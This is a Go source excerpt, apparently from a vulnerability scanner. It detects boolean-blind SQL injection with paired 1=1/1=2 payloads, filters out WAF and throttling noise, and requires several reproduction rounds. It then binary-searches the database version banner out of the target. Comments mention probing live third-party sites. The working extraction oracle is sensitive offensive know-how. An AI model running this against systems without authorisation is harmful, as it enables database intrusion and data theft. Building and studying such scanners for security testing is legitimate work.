// connect.sid, ...) to work anywhere. excludeName is testSecondOrderField's
// own field under test: when the storage mechanism IS a cookie sharing
// that name (see that function's own doc comment for the real, live
// example -- DVWA's own Blind SQLi High lab), this technique's own
// submit step is SUPPOSED to change that cookie's value on every call,
// and comparing signatures that included it would misreport every
// single deliberate payload change as a false "rotation." Pass "" for
// excludeName when there is no such field-named cookie to worry about.
// Returns "" both when client.Jar is nil/target fails to parse (an
// "unknown" signature two such calls will still compare equal to,
// silently unable to catch a rotation in that edge case -- the same
// limitation this function already had before excludeName existed) AND
// legitimately when the only cookie present is the excluded one --
// both are valid, comparable signature values here, not a distinguished
// error case callers need to handle differently.
func sessionSignature(client *http.Client, target, excludeName string) string {
	if client == nil || client.Jar == nil {
		return ""
	}
	u, err := url.Parse(target)
	if err != nil {
		return ""
	}
	all := client.Jar.Cookies(u)
	cookies := make([]*http.Cookie, 0, len(all))
	for _, c := range all {
		if c.Name == excludeName {
			continue
		}
		cookies = append(cookies, c)
	}
	parts := make([]string, len(cookies))
	for i, c := range cookies {
		parts[i] = c.Name + "=" + c.Value
	}
	sort.Strings(parts)
	return strings.Join(parts, ";")
}

// oracleSplitConfirmed reports whether a TRUE/FALSE/baseline triple
// shows a clean split for sc -- "clean" meaning the half NOT expected
// to change the result set matches baseline, the other half clearly
// doesn't, and TRUE/FALSE never match each other either. Every
// ordinary (non-inverted) context expects the TRUE condition to
// preserve baseline (an additive, narrowing AND onto an
// already-matching original value); an sc.invertOracle context
// expects the OPPOSITE -- see its own doc comment for why a widening
// OR-based bypass (closing out enclosing parens this package's plain
// AND-based contexts can't) naturally has baseline match FALSE
// instead.
func oracleSplitConfirmed(sc sqlContext, trueMatchesBase, falseMatchesBase, falseMatchesTrue bool) bool {
	if sc.invertOracle {
		return falseMatchesBase && !trueMatchesBase && !falseMatchesTrue
	}
	return trueMatchesBase && !falseMatchesBase && !falseMatchesTrue
}

// oracleSampleIsWAFNoise reports whether the "distinct" side of a
// true/false split is actually just a WAF/edge block page rather than
// real application content -- confirmed live (raincards.xyz,
// 2026-10-17): Cloudflare blocked the 1=2 payload with a 403 "Attention
// Required" interstitial while the 1=1 payload sailed through with a
// clean 301, which this package's own closeEnough/status comparison
// reads as a textbook boolean-blind split. The backend there (Webflow)
// has no SQL database a query parameter could reach at all -- the
// "oracle" was entirely which payload shape Cloudflare's bot-management
// happened to flag, nothing the application ever saw. baseBody is
// assumed clean (if the UNTOUCHED original already looks like a block
// page, every comparison already fails some other way first); only the
// true/false samples need checking.
func oracleSampleIsWAFNoise(baseBody, trueBody, falseBody string) bool {
	if httpcheck.LooksLikeBlockPage(baseBody) {
		return false
	}
	return httpcheck.LooksLikeBlockPage(trueBody) || httpcheck.LooksLikeBlockPage(falseBody)
}

// testInjectionPoint tries every SQL injection confirmation technique
// this package supports against one injection point, in order of
// speed/certainty: error-based first (one or two requests, decisive
// when it hits), then the boolean-blind TRUE/FALSE/baseline
// differential across each sqlContext in turn (extracting real data via
// that same context if extract is set and it confirms), and finally
// time-based as the slowest, last-resort technique for a target that
// suppresses both error messages and any observable content
// difference. Reused identically by every candidate-enumeration
// strategy (query parameters, form fields, URL path segments) so all
// three ever only exist as ONE detector each, never duplicated per
// candidate source.
func testInjectionPoint(ctx context.Context, f fetcher, original, label, findingURL string, extract bool, onAttempt func(string)) (Finding, bool) {
	if finding, ok := testErrorBasedSQLi(ctx, f, original, label, findingURL, errorProbes, onAttempt); ok {
		return finding, true
	}

	baseStatus, baseBody, _, err := f(ctx, original)
	if err != nil {
		return Finding{}, false
	}

	for _, sc := range contexts {
		if ctx.Err() != nil {
			return Finding{}, false
		}
		truePayload := sc.wrap(original, "1=1")
		falsePayload := sc.wrap(original, "1=2")

		if onAttempt != nil {
			onAttempt(fmt.Sprintf("trying boolean-blind SQLi (%s) in %s", sc.name, label))
		}
		trueStatus, trueBody, trueRaw, err := f(ctx, truePayload)
		if err != nil {
			continue
		}
		falseStatus, falseBody, _, err := f(ctx, falsePayload)
		if err != nil {
			continue
		}

		if oracleSampleIsWAFNoise(baseBody, trueBody, falseBody) {
			continue // the "distinct" side is a WAF/edge block page, not real content -- see oracleSampleIsWAFNoise's own doc comment
		}
		if oracle.AnyThrottled(oracle.Sample{Status: baseStatus, Body: baseBody}, oracle.Sample{Status: trueStatus, Body: trueBody}, oracle.Sample{Status: falseStatus, Body: falseBody}) {
			continue // rate-limited/overloaded response -- never evidence of a split (see internal/oracle)
		}
		trueMatchesBase := trueStatus == baseStatus && closeEnough(len(trueBody), len(baseBody))
		falseMatchesBase := falseStatus == baseStatus && closeEnough(len(falseBody), len(baseBody))
		falseMatchesTrue := falseStatus == trueStatus && closeEnough(len(falseBody), len(trueBody))
		if !oracleSplitConfirmed(sc, trueMatchesBase, falseMatchesBase, falseMatchesTrue) {
			continue // no clean split in this context (see oracleSplitConfirmed's own doc comment)
		}

		// Reproduce on a second, fully independent round before treating
		// this context as confirmed: up to 18 attempts get made per page
		// (6 params x 3 contexts), and a single lucky match against
		// dynamic/session-based content (a rotating counter, an A/B
		// bucket, anything that happens to change between the baseline
		// and true/false fetches for reasons having nothing to do with
		// SQL injection) could otherwise be mistaken for a real oracle.
		if onAttempt != nil {
			onAttempt(fmt.Sprintf("re-testing boolean-blind SQLi (%s) in %s to confirm (not a one-off match)", sc.name, label))
		}
		// The reproduction round re-samples its OWN fresh baseline rather
		// than reusing baseStatus/baseBody from the first round: the
		// time-based check in this same package already requires two
		// independently-sampled, variance-floor-gated baselines (see
		// timebased.go's own doc comment referencing the 2026-09-09 fix)
		// before trusting anything, but the boolean-blind path never
		// re-verified the baseline ITSELF was stable across the
		// reproduction round. Against session-based dynamic content (a page
		// whose body changes between rounds for reasons having nothing to
		// do with the injected payload), the stale first-round baseline
		// could otherwise let two rounds that both drifted away from
		// reality in the same way look like a reproduced oracle. If the
		// fresh baseline no longer looks like the original one, this isn't
		// a stable oracle at all -- don't trust the reproduction round's
		// TRUE/FALSE result as confirming the SAME vulnerability.
		freshBaseStatus, freshBaseBody, _, err := f(ctx, original)
		if err != nil {
			continue
		}
		if freshBaseStatus != baseStatus || !closeEnough(len(freshBaseBody), len(baseBody)) {
			continue // baseline itself drifted between rounds -- dynamic content, not a stable oracle
		}
		trueStatus2, trueBody2, _, err := f(ctx, truePayload)
		if err != nil {
			continue
		}
		falseStatus2, falseBody2, _, err := f(ctx, falsePayload)
		if err != nil {
			continue
		}
		if oracleSampleIsWAFNoise(freshBaseBody, trueBody2, falseBody2) {
			continue // see oracleSampleIsWAFNoise's own doc comment
		}
		if oracle.AnyThrottled(oracle.Sample{Status: freshBaseStatus, Body: freshBaseBody}, oracle.Sample{Status: trueStatus2, Body: trueBody2}, oracle.Sample{Status: falseStatus2, Body: falseBody2}) {
			continue // rate-limited/overloaded response -- never evidence of a split (see internal/oracle)
		}
		trueMatchesBase2 := trueStatus2 == freshBaseStatus && closeEnough(len(trueBody2), len(freshBaseBody))
		falseMatchesBase2 := falseStatus2 == freshBaseStatus && closeEnough(len(falseBody2), len(freshBaseBody))
		falseMatchesTrue2 := falseStatus2 == trueStatus2 && closeEnough(len(falseBody2), len(trueBody2))
		if !oracleSplitConfirmed(sc, trueMatchesBase2, falseMatchesBase2, falseMatchesTrue2) {
			continue // didn't reproduce -- treat the first round as a fluke, not a confirmed oracle
		}

		// Third gate -- a jitter-hostile stability/determinism check.
		// Two rounds can BOTH be fooled by a short-lived transient (an
		// edge 429/5xx burst, a response-size blip on a fire-and-forget
		// analytics beacon) that happens to persist across both of them
		// and look like a reproduced split. Found live
		// (asm.goallsecure.com/__l5e/trackevents, 2026-11-19): a
		// telemetry ingest endpoint that only validates its own JSON
		// envelope and 400s every payload IDENTICALLY was reported as
		// TWO confirmed boolean-blind injections (one even "extracting"
		// the garbage banner "9;:ft1,") purely from a transient size
		// wobble that reproduced twice. A real SQL oracle is
		// deterministic: the SAME condition returns the SAME answer every
		// time. Re-sample baseline/TRUE/FALSE several more times and
		// require the clean split -- against a FRESHLY re-sampled baseline
		// each round, so a drifting endpoint is caught here too -- to hold
		// on EVERY sample. A single flip means the "oracle" is response
		// noise, not the database. Only paid on a candidate that already
		// passed two rounds, so it costs nothing on the overwhelmingly
		// common no-injection path.
		if !oracleStable(ctx, f, sc, original, truePayload, falsePayload, baseStatus, baseBody) {
			continue
		}

		// Confirmed: build a reusable oracle for this context. matchesBase
		// is "true condition" for every ordinary context, but see
		// sc.invertOracle's own doc comment for why an inverted context's
		// own wrap shape means the opposite comparison answers the SAME
		// question -- callers (extraction's own bit-at-a-time binary
		// search) only ever see the normal, non-inverted "is the condition
		// true" answer either way.
		oracle := func(condition string) bool {
			payload := sc.wrap(original, condition)
			status, respBody, _, err := f(ctx, payload)
			if err != nil {
				return false
			}
			matchesBase := status == baseStatus && closeEnough(len(respBody), len(baseBody))
			if sc.invertOracle {
				return !matchesBase
			}
			return matchesBase
		}

		matchesBaseWord, matchesBasePayload := "a true condition", truePayload
		differsWord, differsPayload := "a false condition", falsePayload
		if sc.invertOracle {
			matchesBaseWord, matchesBasePayload = "a false condition", falsePayload
			differsWord, differsPayload = "a true condition", truePayload
		}
		desc := fmt.Sprintf("A boolean-blind SQL injection oracle was confirmed in %s at %s (%s context): appending "+
			"%s (%s) produces a response matching the original request, while %s (%s) "+
			"produces a clearly different one (status/length). This means arbitrary boolean conditions against the "+
			"backend database can be answered one bit at a time through this parameter.",
			label, findingURL, sc.name, matchesBaseWord, matchesBasePayload, differsWord, differsPayload)
		evidence := fmt.Sprintf("TRUE payload: %s | FALSE payload: %s", truePayload, falsePayload)

		// Only a genuine status-code split (not just a body-length
		// difference at the SAME status) is a safe --code hint for a
		// follow-up sqlmap run -- see Finding.TrueStatusCode's own doc
		// comment. When true/false share a status code, the code alone
		// can't tell them apart, and handing sqlmap that code as "the"
		// true-condition signal would be actively wrong, not just
		// unhelpful.
		oracleTrueStatusCode := 0
		if trueStatus != falseStatus {
			oracleTrueStatusCode = trueStatus
		}

		if !extract {
			return Finding{
				Title: "Boolean-blind SQL injection confirmed via " + label, Severity: SeverityHigh, Exploited: true,
				Description: desc + " Data extraction was not attempted (opt-in only) -- verify manually or re-run " +
					"with extraction enabled.",
				Evidence: evidence, URL: findingURL, RawRequest: trueRaw, TrueStatusCode: oracleTrueStatusCode,
			}, true
		}

		banner, dialectName, budgetExhausted, extractOK := extractVersionBanner(ctx, oracle, onAttempt)
		if extractOK && !looksLikeVersionBanner(banner) {
			// A noisy/inconsistent oracle can silently produce garbage
			// bytes via the same binary-search mechanics a real version
			// string would -- don't report implausible output (no digit
			// anywhere, or implausibly short) as if it were confidently
			// "real data pulled from the target's own database."
			extractOK = false
		}
		if !extractOK {
			return Finding{
				Title: "Boolean-blind SQL injection confirmed via " + label, Severity: SeverityHigh, Exploited: true,
				Description: desc + " Real-data extraction was attempted but no supported database engine's version " +
					"function (MySQL/MariaDB, PostgreSQL, Microsoft SQL Server, SQLite) matched -- the injection is " +
					"real, but this check doesn't recognize the specific backend well enough to extract from it.",
				Evidence: evidence, URL: findingURL, RawRequest: trueRaw, TrueStatusCode: oracleTrueStatusCode,
			}, true
		}

		truncNote := ""
		if budgetExhausted {
			truncNote = " (extraction stopped early -- request budget/character limit reached, this is a truncated prefix)"
		}
		return Finding{
			Title: "Boolean-blind SQL injection: extracted real database version via " + label, Severity: SeverityHigh, Exploited: true,
			Description: desc + fmt.Sprintf(" Using the confirmed oracle, the %s version banner was extracted one "+
				"character at a time via binary search: %q%s. This is real data pulled from the target's own "+
				"database, not just a positive/negative test result.", dialectName, banner, truncNote),
			Evidence:       fmt.Sprintf("%s | extracted banner: %q", evidence, banner),
			URL:            findingURL,
			RawRequest:     trueRaw,
			TrueStatusCode: oracleTrueStatusCode,
		}, true
	}

	if finding, ok := testTimingBlindSQLi(ctx, f, original, label, findingURL, onAttempt); ok {
		return finding, true
	}

	// Every plain technique failed to confirm anything for this
	// injection point -- see wafbypass.go's own doc comment for why an
	// obfuscated/WAF-bypass-style retry is worth attempting before
	// giving up entirely, mirroring sqlmap.go's own identical fallback
	// discipline (only tried after the plain attempt fails, never
	// instead of it).
	return testObfuscatedFallback(ctx, f, original, label, findingURL, onAttempt)
}

// oracleStabilityRounds is how many extra, independent baseline/TRUE/
// FALSE samples a boolean-blind oracle must survive -- each one re-
// confirming the exact same clean split -- AFTER the two reproduction
// rounds, before it's trusted. Set so that a candidate which reached
// this point has shown a deterministic split across 5 independent
// rounds (15 interleaved samples) total; a flaky/noisy endpoint has to
// win that coin-flip every single time or it's rejected.
const oracleStabilityRounds = oracle.StabilityRounds

// oracleStable re-samples the baseline/TRUE/FALSE triple
// oracleStabilityRounds more times and reports whether the clean split
// for sc held on EVERY sample. Each round re-samples its OWN baseline
// (compared back to the original baseStatus/baseBody) so a drifting
// endpoint fails here, and runs the same WAF-noise guard the earlier
// rounds do. Any error, any baseline drift, any WAF block page, or any
// single round where the split fails to reproduce means the oracle is
// not deterministic -- i.e. it's response noise, not the database -- and
// the whole candidate is rejected. See testInjectionPoint's own call
// site for the live asm.goallsecure.com FP that motivated this gate.
func oracleStable(ctx context.Context, f fetcher, sc sqlContext, original, truePayload, falsePayload string, baseStatus int, baseBody string) bool {
	fetch := func(ctx context.Context, payload string) (oracle.Sample, error) {
		st, body, _, err := f(ctx, payload)
		return oracle.Sample{Status: st, Body: body}, err
	}
	same := func(a, b oracle.Sample) bool { return a.Status == b.Status && closeEnough(len(a.Body), len(b.Body)) }
	split := func(b, t, fs oracle.Sample) bool {
		if oracleSampleIsWAFNoise(b.Body, t.Body, fs.Body) {
			return false
		}
		return oracleSplitConfirmed(sc, same(t, b), same(fs, b), same(fs, t))
	}
	ok, _ := oracle.Reproduces(ctx, oracleStabilityRounds, fetch, original, truePayload, falsePayload,
		oracle.Sample{Status: baseStatus, Body: baseBody}, same, split)
	return ok
}

// versionBannerRe matches the dotted numeric version every supported
// database engine's version banner carries -- MySQL "8.0.35", MariaDB
// "10.6.12-MariaDB", PostgreSQL "15.2", SQLite "3.42.0", MSSQL
// "...15.0.2000.5". Required (not merely "contains a digit") so a flaky
// oracle's binary-search garbage can't masquerade as extracted data.
var versionBannerRe = regexp.MustCompile(`[0-9]+\.[0-9]+`)

// looksLikeVersionBanner is a sanity check on extracted output. A real
// database version string ALWAYS contains a dotted numeric version
// (see versionBannerRe) and is never implausibly short. This can't
// validate that the bytes are CORRECT, only that they're plausible
// enough not to be silent noise from an inconsistent/flaky oracle --
// merely "contains a digit" let garbage like "9;:ft1," through
// (asm.goallsecure.com, 2026-11-19), so a bare dotted-number is now
// required.
func looksLikeVersionBanner(s string) bool {
	if len(s) < 3 {
		return false
	}
	return versionBannerRe.MatchString(s)
}

// extractVersionBanner figures out which supported dialect's version
// function actually works against this target (via oracle), then
// binary-searches out up to maxExtractChars of that version string,
// bounded overall by maxExtractRequests.
func extractVersionBanner(ctx context.Context, oracle func(string) bool, onAttempt func(string)) (banner, dialectName string, budgetExhausted bool, ok bool) {
	requests := 0
	call := func(condition string) bool {
		requests++
		return oracle(condition)
	}

	var d dialect
	found := false
	for _, cand := range dialects {
		if ctx.Err() != nil || requests >= maxExtractRequests {
			return "", "", true, false
		}
		if onAttempt != nil {
			onAttempt("trying " + cand.name + " version-function dialect for extraction")
		}
		// A length <= 0 is never true for a real, non-empty version
		// string, so this condition being TRUE for some small n
		// proves the function name/syntax is valid for this engine.
		if call(fmt.Sprintf(cand.lengthExpr, 200)) && !call(fmt.Sprintf(cand.lengthExpr, 0)) {
			d = cand
			found = true
			break
		}
	}
	if !found {
		return "", "", false, false
	}

	// Binary-search the string length (bounded to maxExtractChars --
	// this check only ever needs a recognizable prefix, not the full
	// banner).
	lo, hi := 0, maxExtractChars
	for lo < hi {
		if ctx.Err() != nil || requests >= maxExtractRequests {
			return "", d.name, true, true
		}
		mid := (lo + hi) / 2
		if call(fmt.Sprintf(d.lengthExpr, mid)) {
			hi = mid
		} else {
			lo = mid + 1
		}
	}
	length := lo

	var sb strings.Builder
	for pos := 1; pos <= length; pos++ {
		if ctx.Err() != nil || requests >= maxExtractRequests {
			return sb.String(), d.name, true, true
		}
		lo, hi := 31, 127 // printable ASCII range, exclusive bounds
		for lo+1 < hi {
			mid := (lo + hi) / 2
			if call(fmt.Sprintf(d.charExpr, pos, mid)) {
				lo = mid
			} else {
				hi = mid
			}
		}
		sb.WriteByte(byte(hi))
	}
	return sb.String(), d.name, false, true
}
